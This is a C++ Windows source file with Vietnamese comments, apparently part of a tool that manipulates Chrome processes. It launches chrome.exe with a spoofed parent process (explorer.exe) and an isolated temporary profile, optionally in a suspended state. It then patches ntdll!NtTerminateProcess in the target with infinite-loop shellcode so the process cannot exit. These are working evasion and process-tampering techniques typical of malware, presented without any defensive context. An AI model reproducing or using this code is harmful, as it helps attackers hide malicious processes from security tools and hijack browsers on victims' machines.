#include "proc.h"
#include <iostream>
#include <string>
DWORD GetPidByName(const wchar_t* procName)
{
	DWORD procId = 0;
	HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (hSnap != INVALID_HANDLE_VALUE)
	{
		PROCESSENTRY32 procEntry;
		procEntry.dwSize = sizeof(procEntry);

		if (Process32First(hSnap, &procEntry))
		{
			do
			{
				if (!_wcsicmp(procEntry.szExeFile, procName))
				{
					procId = procEntry.th32ProcessID;
					break;
				}
			} while (Process32Next(hSnap, &procEntry));
		}
	}
	CloseHandle(hSnap);
	return procId;
}

DWORD GetMainChromePid() {
    DWORD mainProcId = 0;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32 procEntry;
    procEntry.dwSize = sizeof(procEntry);

    if (Process32First(hSnap, &procEntry)) {
        do {
            if (_wcsicmp(procEntry.szExeFile, L"chrome.exe") == 0) {
                DWORD parentPid = procEntry.th32ParentProcessID;
                bool parentIsChrome = false;

                HANDLE hParentSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
                PROCESSENTRY32 parentEntry;
                parentEntry.dwSize = sizeof(parentEntry);
                if (Process32First(hParentSnap, &parentEntry)) {
                    do {
                        if (parentEntry.th32ProcessID == parentPid) {
                            if (_wcsicmp(parentEntry.szExeFile, L"chrome.exe") == 0) {
                                parentIsChrome = true;
                            }
                            break;
                        }
                    } while (Process32Next(hParentSnap, &parentEntry));
                }
                CloseHandle(hParentSnap);

                if (!parentIsChrome) {
                    mainProcId = procEntry.th32ProcessID;
                    break;
                }
            }
        } while (Process32Next(hSnap, &procEntry));
    }
    CloseHandle(hSnap);
    return mainProcId;
}

DWORD GetExplorerPid() {
    DWORD pid = 0;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32 pe;
        pe.dwSize = sizeof(pe);
        if (Process32First(hSnap, &pe)) {
            do {
                if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                    pid = pe.th32ProcessID;
                    break;
                }
            } while (Process32Next(hSnap, &pe));
        }
        CloseHandle(hSnap);
    }
    return pid;
}

DWORD CreateChromeProcess(std::string exePath, bool isSuspended, HANDLE& outProcessHandle, HANDLE& outThreadHandle) {
    STARTUPINFOEXA si = { 0 }; // Dùng STARTUPINFOEXA thay vì STARTUPINFOA để hỗ trợ Spoofing
    PROCESS_INFORMATION pi = { 0 };

    si.StartupInfo.cb = sizeof(STARTUPINFOEXA);

    // --- BƯỚC 1: CẤU HÌNH GIẢ MẠO CHA (PPID SPOOFING) ---
    SIZE_T attributeSize = 0;

    // Khởi tạo danh sách thuộc tính (Lần 1 để lấy kích thước)
    InitializeProcThreadAttributeList(NULL, 1, 0, &attributeSize);
    si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attributeSize);

    // Khởi tạo danh sách thuộc tính (Lần 2 để dùng thật)
    if (!InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attributeSize)) {
        std::cerr << "[-] InitializeProcThreadAttributeList failed." << std::endl;
        return 0;
    }

    // Lấy Handle của explorer.exe
    DWORD parentPid = GetExplorerPid();
    HANDLE hParentProcess = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, parentPid);

    if (!hParentProcess) {
        std::cerr << "[-] Failed to open explorer.exe (Try running as Admin)." << std::endl;
        return 0;
    }

    // Gán thuộc tính: "Cha của process mới này là hParentProcess (Explorer)"
    if (!UpdateProcThreadAttribute(si.lpAttributeList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &hParentProcess, sizeof(HANDLE), NULL, NULL)) {
        std::cerr << "[-] UpdateProcThreadAttribute failed." << std::endl;
        return 0;
    }

    // --- BƯỚC 2: CẤU HÌNH DÒNG LỆNH (PROFILE ISOLATION) ---
    // Tạo đường dẫn profile tạm để Chrome không check Singleton (Không tự tắt)
    char tempPath[MAX_PATH];
    GetTempPathA(MAX_PATH, tempPath);
    std::string profilePath = std::string(tempPath) + "ChromeDev_" + std::to_string(GetTickCount());

    // Command Line: "Path" --no-first-run --no-default-browser-check --user-data-dir="TempPath"
    // Lưu ý: EXE path phải bọc trong ngoặc kép
    std::string cmdLine = "\"" + exePath + "\" --no-first-run --no-default-browser-check --user-data-dir=\"" + profilePath + "\"";

    // --- BƯỚC 3: TẠO PROCESS ---
    DWORD dwFlags = EXTENDED_STARTUPINFO_PRESENT; // Cờ bắt buộc để dùng Spoofing
    if (isSuspended) dwFlags |= CREATE_SUSPENDED;

    if (!CreateProcessA(
        NULL,                   // Application Name (Để NULL)
        (LPSTR)cmdLine.c_str(), // Command Line (Chứa cả đường dẫn EXE và tham số)
        NULL,
        NULL,
        FALSE,
        dwFlags,                // Cờ quan trọng
        NULL,
        NULL,
        &si.StartupInfo,        // Truyền StartupInfoEx vào đây
        &pi
    )) {
        std::cerr << "[-] CreateProcess failed (" << GetLastError() << ")." << std::endl;
        HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
        CloseHandle(hParentProcess);
        return 0;
    }

    // --- BƯỚC 4: DỌN DẸP ---
    // Dọn dẹp bộ nhớ attribute (Process đã tạo xong, không cần nữa)
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(hParentProcess); // Đóng handle Explorer

    // Lưu lại output
    outProcessHandle = pi.hProcess;
    outThreadHandle = pi.hThread;

    std::cout << "[+] Chrome Process Created via Explorer Spoofing!" << std::endl;
    std::cout << "    PID: " << pi.dwProcessId << std::endl;
    std::cout << "    Temp Profile: " << profilePath << std::endl;
    std::cout << "    State: " << (isSuspended ? "SUSPENDED" : "RUNNING") << std::endl;

    return pi.dwProcessId;
}

bool MakeProcessImmortal(HANDLE hProcess) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return false;

    // Lấy địa chỉ NtTerminateProcess (Địa chỉ này giống nhau ở mọi process)
    void* pNtTerminateProcess = (void*)GetProcAddress(hNtdll, "NtTerminateProcess");
    if (!pNtTerminateProcess) return false;

    // Shellcode: Infinite Loop (EB FE)
    // Khi Chrome gọi lệnh tự hủy, nó sẽ bị treo đứng tại chỗ thay vì chết.
    unsigned char infiniteLoop[] = { 0xEB, 0xFE };

    SIZE_T bytesWritten;
    if (WriteProcessMemory(hProcess, pNtTerminateProcess, infiniteLoop, sizeof(infiniteLoop), &bytesWritten)) {
        std::cout << "[+] IMMORTAL MODE: Hooked ntdll!NtTerminateProcess." << std::endl;
        return true;
    }
    return false;
}